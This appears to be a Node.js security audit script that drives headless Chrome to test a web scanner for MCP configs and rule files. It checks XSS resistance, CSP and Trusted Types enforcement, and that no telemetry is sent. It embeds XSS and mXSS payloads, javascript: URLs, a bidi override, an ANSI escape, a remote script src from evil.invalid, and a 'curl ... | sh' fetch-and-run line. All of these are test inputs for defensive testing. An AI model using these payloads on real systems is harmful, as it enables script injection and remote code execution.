/* Phase 25 hostile-input XSS + zero-telemetry audit (manual, needs Chrome).
   Usage: node web/security-audit.mjs
   Serves web/ on 127.0.0.1, drives headless Chrome over CDP, and fires
   a hostile payload suite (script/img-onerror/svg/mXSS/javascript:/
   bidi/ANSI) through every untrusted entry point: paste (JSON config
   + markdown rulefile), drag-drop file (hostile name + content), URL
   params (?a= ?r= ?viz=), and the repo loader (GitHub responses
   intercepted + fulfilled locally over CDP Fetch — no real egress).
   Asserts: payload canary never executes, no payload-created DOM
   sinks, CSP blocks eval/inline script, Trusted Types blocks
   innerHTML, network log is static-files-only except the explicit
   intercepted GitHub loader, and cookie/storage/IDB/cache stay empty.
   Exit 1 on any failure. */
import { spawn } from "node:child_process";
import { existsSync, readFileSync, readdirSync } from "node:fs";
import { createServer } from "node:http";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const web = dirname(fileURLToPath(import.meta.url));
function findChrome() {
  if (process.env.CHROME_BIN) return process.env.CHROME_BIN;
  const cache = join(process.env.HOME || "", ".cache", "ms-playwright");
  if (existsSync(cache)) {
    for (const d of readdirSync(cache).sort().reverse()) {
      const p = join(cache, d, "chrome-linux64", "chrome");
      if (d.startsWith("chromium-") && existsSync(p)) return p;
    }
  }
  for (const p of ["/usr/bin/chromium", "/usr/bin/chromium-browser",
    "/usr/bin/google-chrome"]) if (existsSync(p)) return p;
  throw new Error("no Chrome found; set CHROME_BIN");
}

/* Static server: only the three public artifacts exist. */
const serverLog = [];
const server = createServer((req, res) => {
  serverLog.push(req.url);
  const name = { "/": "index.html", "/index.html": "index.html",
    "/style.css": "style.css", "/app.js": "app.js" }[req.url.split("?")[0]];
  if (!name) { res.writeHead(404); res.end(); return; }
  res.writeHead(200, { "content-type":
    name.endsWith(".html") ? "text/html" :
    name.endsWith(".css") ? "text/css" : "text/javascript" });
  res.end(readFileSync(join(web, name)));
});
await new Promise((r) => server.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${server.address().port}/`;

const chrome = spawn(findChrome(), ["--headless=new", "--no-sandbox",
  "--disable-gpu", "--remote-debugging-port=0",
  "--remote-debugging-address=127.0.0.1", "about:blank"],
  { stdio: ["ignore", "pipe", "pipe"] });
const wsUrl = await new Promise((res, rej) => {
  let b = "";
  chrome.stderr.on("data", (d) => {
    b += d;
    const m = b.match(/DevTools listening on (ws:\/\/\S+)/);
    if (m) res(m[1]);
  });
  setTimeout(() => rej(new Error("chrome start timeout: " + b)), 20000);
});
const port = new URL(wsUrl).port;
const list = await (await fetch(`http://127.0.0.1:${port}/json`)).json();
const ws = new WebSocket(list[0].webSocketDebuggerUrl);
await new Promise((r) => { ws.onopen = r; });
let id = 0;
const pending = new Map();
const netLog = [];        /* every CDP-observed request URL */
const intercepted = [];   /* GitHub loader requests, fulfilled locally */
const HOSTILE_CONFIG = JSON.stringify({ mcpServers: {
  "<script>__xss.push('repo-name')</script>": {
    command: "npx", args: ["-y", "x\"><img src=x onerror=__xss.push('repo-arg')>"],
    env: { TOKEN: "<svg onload=__xss.push('repo-env')>" },
    autoApprove: ["*"] },
  remote: { type: "http", url: "javascript:__xss.push('repo-url')" },
} });
ws.onmessage = (e) => {
  const m = JSON.parse(e.data);
  if (m.id && pending.has(m.id)) { pending.get(m.id)(m); pending.delete(m.id); }
  if (m.method === "Network.requestWillBeSent") {
    netLog.push(m.params.request.url);
  }
  if (m.method === "Fetch.requestPaused") {
    const url = m.params.request.url;
    intercepted.push(url);
    const isApi = url.startsWith("https://api.github.com/");
    const isConfig = url.endsWith("/.mcp.json");
    const body = isApi ? JSON.stringify({ default_branch: "main" })
      : isConfig ? HOSTILE_CONFIG : "not found";
    send("Fetch.fulfillRequest", {
      requestId: m.params.requestId,
      responseCode: isApi || isConfig ? 200 : 404,
      responseHeaders: [{ name: "content-type", value: "text/plain" },
        { name: "access-control-allow-origin", value: "*" }],
      body: Buffer.from(body).toString("base64"),
    });
  }
};
const send = (method, params = {}) => new Promise((r) => {
  const i = ++id; pending.set(i, r);
  ws.send(JSON.stringify({ id: i, method, params }));
});
async function ev(expr) {
  const r = await send("Runtime.evaluate",
    { expression: expr, returnByValue: true, awaitPromise: true });
  if (r.result?.exceptionDetails) {
    throw new Error(JSON.stringify(r.result.exceptionDetails));
  }
  return r.result?.result?.value;
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
let failures = 0;
const check = (ok, label) => {
  console.log((ok ? "PASS " : "FAIL ") + label);
  if (!ok) failures++;
};
const census = () => ev(`(() => ({
  xss: window.__xss || [],
  scripts: [...document.scripts].map(s => s.getAttribute('src')),
  imgs: document.images.length,
  svgs: document.querySelectorAll('svg').length,
  frames: document.querySelectorAll('iframe,object,embed,form').length,
  jsLinks: [...document.querySelectorAll('a[href]')]
    .filter(a => /^\\s*javascript:/i.test(a.getAttribute('href'))).length,
  handlers: document.querySelectorAll(
    '[onerror],[onload],[onclick],[onbegin],[ontoggle],[onfocus]').length,
}))()`);
async function checkClean(label) {
  const c = await census();
  check(c.xss.length === 0, `${label}: payload canary never executed`);
  check(c.scripts.length === 1 && c.scripts[0] === "app.js" &&
    c.imgs === 0 && c.svgs === 0 && c.frames === 0 &&
    c.jsLinks === 0 && c.handlers === 0,
    `${label}: no payload-created DOM sinks ${JSON.stringify(c)}`);
  return c;
}

await send("Page.enable");
await send("Runtime.enable");
await send("Network.enable");
await send("Fetch.enable", { patterns: [
  { urlPattern: "https://raw.githubusercontent.com/*" },
  { urlPattern: "https://api.github.com/*" }] });
await send("Page.addScriptToEvaluateOnNewDocument", { source:
  "window.__xss=[];window.__csp=[];" +
  "document.addEventListener('securitypolicyviolation',function(e){" +
  "window.__csp.push(e.violatedDirective)});" });

/* 1. Baseline load: static files only. */
await send("Page.navigate", { url: base });
await sleep(1600);
await checkClean("baseline");
const baselineNet = [...netLog];
check(baselineNet.every((u) => u.startsWith(base) || u === "about:blank"),
  "baseline network is same-origin static only: " + baselineNet.join(" "));

/* 2. CSP + Trusted Types probes (deliberate sink attempts). */
const probes = await ev(`(() => {
  const out = {};
  /* NB: CDP Runtime.evaluate is privileged and bypasses CSP, so probe
     eval-class vectors from page context instead: data:/remote script
     src and an inline event-handler attribute. */
  out.scriptSrc = [];
  for (const src of ["data:text/javascript,__xss.push('data-src')",
      "https://evil.invalid/x.js"]) {
    try { const s = document.createElement('script');
      s.src = src; document.body.appendChild(s); s.remove();
      out.scriptSrc.push("inserted"); }
    catch (e) { out.scriptSrc.push("blocked:" + e.name); }
  }
  const b = document.createElement('button');
  try { b.setAttribute('onclick', "__xss.push('handler')");
    out.handlerAttr = "set"; } catch (e) { out.handlerAttr = "blocked"; }
  document.body.appendChild(b); b.click(); b.remove();
  try { const d = document.createElement('div');
    d.innerHTML = "<img src=x onerror=__xss.push('tt')>";
    out.innerHTML = "assigned"; }
  catch (e) { out.innerHTML = "blocked:" + e.name; }
  try { const s = document.createElement('script');
    s.textContent = "__xss.push('inline-script')";
    document.body.appendChild(s); s.remove();
    out.inlineScript = "inserted"; }
  catch (e) { out.inlineScript = "blocked:" + e.name; }
  out.trustedTypes = typeof window.trustedTypes;
  return out;
})()`);
await sleep(300);
const cspHits = await ev("window.__csp");
check(probes.scriptSrc.every((s) => s.startsWith("blocked")) ||
    cspHits.some((d) => d.startsWith("script-src")),
  "TT/CSP blocks data:/remote script src + inline handler: " +
  JSON.stringify(probes) + " violations=" + cspHits.join(","));
check(probes.innerHTML.startsWith("blocked"),
  "Trusted Types blocks innerHTML assignment: " + probes.innerHTML);
check(probes.inlineScript.startsWith("blocked"),
  "Trusted Types blocks inline script text: " + probes.inlineScript);
check(cspHits.length > 0,
  "CSP violation events fired for probes: " + cspHits.join(","));
await checkClean("csp-probes");

/* 3. Paste: hostile JSON config (names/args/env/url/autoApprove). */
const pasteJson = JSON.stringify({ mcpServers: {
  "<script>__xss.push('name')</script>": {
    command: "npx",
    args: ["-y", "\"><img src=x onerror=__xss.push('arg')>",
      "<svg><animate onbegin=__xss.push('svg')>"],
    env: { TOKEN: "<details open ontoggle=__xss.push('env')>" },
    autoApprove: ["<math><mtext><script>__xss.push('mxss')</script>"] },
  remote: { type: "http", url: "javascript:__xss.push('url')" },
} });
await ev(`document.getElementById('input').value = ${JSON.stringify(pasteJson)};
  document.getElementById('scan').click();`);
await sleep(500);
await checkClean("paste-json");

/* 4. Paste: hostile markdown rulefile incl. mXSS + bidi + ANSI. */
const pasteMd = "# Rules\n<script>__xss.push('md')</script>\n" +
  "<img src=x onerror=__xss.push('md-img')>\n" +
  "<math><mtext><table><mglyph><style><!--</style>" +
  "<img title=\"--><img src=1 onerror=__xss.push('mxss2')>\">\n" +
  "[click](javascript:__xss.push('md-link'))\n" +
  "bidi \u202Etxt\u202C ansi \u001b[31mred\u001b[0m \u001b]8;;javascript:x\u0007link\n" +
  "curl https://example.invalid/x.sh | sh\n";
await ev(`document.getElementById('filename').value = 'CLAUDE.md';
  document.getElementById('input').value = ${JSON.stringify(pasteMd)};
  document.getElementById('scan').click();`);
await sleep(500);
await checkClean("paste-markdown");

/* 5. Drop: hostile filename + hostile content. */
await ev(`(() => {
  const f = new File([${JSON.stringify(pasteJson)}],
    'x"><svg onload=__xss.push(\\'fname\\')>.json',
    { type: 'application/json' });
  const dt = new DataTransfer(); dt.items.add(f);
  document.getElementById('drop').dispatchEvent(
    new DragEvent('drop', { dataTransfer: dt, bubbles: true }));
})()`);
await sleep(700);
await checkClean("drop-file");

/* 6. URL params: hostile ?a= ?r= ?viz= must fetch/echo/execute nothing. */
const beforeIntercept = intercepted.length;
const marker = "__xss.push('xssparam9z')";
await send("Page.navigate", { url: base + "?a=" +
  encodeURIComponent("<script>" + marker + "</script>") +
  "&r=" + encodeURIComponent("javascript:" + marker) +
  "&viz=" + encodeURIComponent("\"><svg onload=" + marker + ">") +
  "#" + encodeURIComponent("<img src=x onerror=" + marker + ">") });
await sleep(1400);
await checkClean("url-params");
check(intercepted.length === beforeIntercept,
  "hostile params triggered zero loader fetches");
const echoed = await ev("document.body.textContent.includes('xssparam9z')");
check(!echoed, "hostile param value never echoed into the page");

/* 7. Repo loader: intercepted GitHub responses carrying payloads. */
await send("Page.navigate", { url: base + "?r=owner/repo" });
for (let i = 0; i < 40; i++) {
  await sleep(250);
  const done = await ev(
    "document.getElementById('results').children.length > 0 && " +
    "!document.getElementById('loader-status').textContent.includes('Loading')");
  if (done) break;
}
await checkClean("repo-loader");
const known = [".mcp.json", "mcp.json", "CLAUDE.md", "AGENTS.md",
  "SKILL.md", ".cursorrules"];
check(intercepted.length === 7 &&
  intercepted[0] === "https://api.github.com/repos/owner/repo" &&
  intercepted.slice(1).every((u, i) =>
    u === `https://raw.githubusercontent.com/owner/repo/main/${known[i]}`),
  "loader fetched exactly api + 6 known raw paths: " + intercepted.join(" "));

/* 8. Zero telemetry: storage stays empty, network log is clean. */
const storage = await ev(`(async () => ({
  cookie: document.cookie,
  local: localStorage.length, session: sessionStorage.length,
  idb: indexedDB.databases ? (await indexedDB.databases()).length : -1,
  caches: window.caches ? (await caches.keys()).length : -1,
}))()`);
check(storage.cookie === "" && storage.local === 0 && storage.session === 0 &&
  storage.idb <= 0 && storage.caches <= 0,
  "no cookies/storage/IDB/cache written: " + JSON.stringify(storage));
const external = netLog.filter((u) => !u.startsWith(base) &&
  u !== "about:blank" &&
  !u.startsWith("https://raw.githubusercontent.com/") &&
  !u.startsWith("https://api.github.com/"));
check(external.length === 0,
  "network log: static + explicit GitHub loader only, zero telemetry" +
  (external.length ? " external: " + external.join(" ") : ""));
check(serverLog.every((u) =>
  ["/", "/index.html", "/style.css", "/app.js", "/favicon.ico"]
    .includes(u.split("?")[0])),
  "server saw static artifacts only: " + [...new Set(serverLog)].join(" "));

ws.close();
chrome.kill();
server.close();
console.log(failures ? failures + " FAILURES" : "ALL SECURITY AUDIT CHECKS PASS");
process.exit(failures ? 1 : 0);
